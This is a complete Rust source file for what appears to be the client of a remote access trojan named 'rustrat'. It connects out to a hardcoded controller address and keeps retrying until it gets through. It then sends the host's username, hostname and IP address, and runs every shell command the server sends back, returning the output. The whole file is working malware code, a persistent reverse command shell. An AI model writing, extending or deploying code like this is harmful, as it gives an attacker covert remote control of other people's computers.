use tokio::{
    io::{AsyncBufReadExt, AsyncWriteExt, BufReader},
    net::TcpStream,
    process::Command,
    time::{timeout, Duration, sleep}
};
use std::{
    error::Error,
    path::Path,
    env,
    time::Duration as StdDuration
};
use serde_json;
use rustrat::{ClientInfo, CommandOutput};
use local_ip_address::local_ip;
use whoami;
use hostname::get;

#[tokio::main]
async fn main() -> Result<(), Box<dyn Error>> {
    let addr = "172.20.0.2:7878";

    loop {
        match TcpStream::connect(addr).await {
            Ok(stream) => {
                println!("[+] Connected to server");
                if let Err(e) = handle_connection(stream).await {
                    eprintln!("[X] Connection error: {:?}", e);
                    println!("[!] Reconnecting in 5 seconds...");
                    sleep(Duration::from_secs(5)).await;
                }
            },
            Err(e) => {
                eprintln!("[X] Failed to connect: {}", e);
                println!("[!] Retrying connection in 5 seconds...");
                sleep(Duration::from_secs(5)).await;
            }
        }
    }
}

async fn handle_connection(mut stream: TcpStream) -> Result<(), Box<dyn Error>> {
    let (reader, mut writer) = stream.split();
    let mut reader = BufReader::new(reader);

    // Send client info
    let client_info = get_client_info()?;
    let json = serde_json::to_string(&client_info)?;
    writer.write_all(json.as_bytes()).await?;
    writer.write_all(b"\n").await?;

    println!("[+] Sent client info. Waiting for commands...");

    let mut line = String::new();

    loop {
        line.clear();
        match reader.read_line(&mut line).await {
            Ok(0) => {
                println!("[X] Server closed the connection.");
                break; // Server disconnected
            },
            Ok(_) => {},
            Err(e) => {
                eprintln!("[X] Read error: {}", e);
                break;
            }
        }

        let trimmed = line.trim();
        if trimmed.is_empty() {
            continue;
        }

        let response = execute_command(trimmed).await;
        writer.write_all(response.as_bytes()).await?;
        writer.write_all(b"\n").await?;
    }

    Ok(())
}

fn get_client_info() -> Result<ClientInfo, Box<dyn Error>> {
    let username = whoami::username();
    let hostname = get()?.to_string_lossy().into_owned();
    let ip = local_ip().map_err(|e| e.to_string())?;

    Ok(ClientInfo {
        username,
        hostname,
        ip,
    })
}

async fn execute_command(cmd: &str) -> String {
    println!("[!] Executing command: '{}'", cmd);

    let parts: Vec<&str> = cmd.trim().split_whitespace().collect();
    if parts.is_empty() {
        return serde_json::to_string(&CommandOutput {
            stdout: "".into(),
            stderr: "".into(),
            exit_status: None,
            error: Some("Empty command".into()),
        }).unwrap_or_else(|e| format!("{{ \"error\": \"JSON serialization failed: {}\" }}", e));
    }

    if parts[0] == "cd" {
        let result = handle_cd(parts.get(1).copied()).await;
        return serde_json::to_string(&result).unwrap_or_else(|e| format!("{{ \"error\": \"JSON serialization failed: {}\" }}", e));
    }

    let timeout_duration = Duration::from_secs(10);
    let command_result = timeout(timeout_duration, run_command(parts)).await;

    let output = match command_result {
        Ok(Ok(output)) => output,
        Ok(Err(e)) => CommandOutput {
            stdout: "".into(),
            stderr: "".into(),
            exit_status: None,
            error: Some(format!("Command execution failed: {}", e)),
        },
        Err(_) => CommandOutput {
            stdout: "".into(),
            stderr: "".into(),
            exit_status: None,
            error: Some("Command timed out after 10 seconds".into()),
        },
    };

    serde_json::to_string(&output).unwrap_or_else(|e| format!("{{ \"error\": \"JSON serialization failed: {}\" }}", e))
}

async fn run_command(parts: Vec<&str>) -> Result<CommandOutput, Box<dyn Error>> {
    let mut command = Command::new(parts[0]);
    if parts.len() > 1 {
        command.args(&parts[1..]);
    }

    let output = command.output().await?;
    let stdout = String::from_utf8_lossy(&output.stdout).into_owned();
    let stderr = String::from_utf8_lossy(&output.stderr).into_owned();
    let exit_status = output.status.code();

    Ok(CommandOutput {
        stdout,
        stderr,
        exit_status,
        error: None,
    })
}

async fn handle_cd(path: Option<&str>) -> CommandOutput {
    match path {
        Some(p) => {
            let target = Path::new(p);
            match env::set_current_dir(target) {
                Ok(()) => CommandOutput {
                    stdout: format!("Changed directory to {}", target.display()),
                    stderr: "".into(),
                    exit_status: Some(0),
                    error: None,
                },
                Err(e) => CommandOutput {
                    stdout: "".into(),
                    stderr: "".into(),
                    exit_status: None,
                    error: Some(format!("Failed to change directory: {}", e)),
                },
            }
        }
        None => CommandOutput {
            stdout: "".into(),
            stderr: "".into(),
            exit_status: None,
            error: Some("No directory specified for cd".into()),
        },
    }
}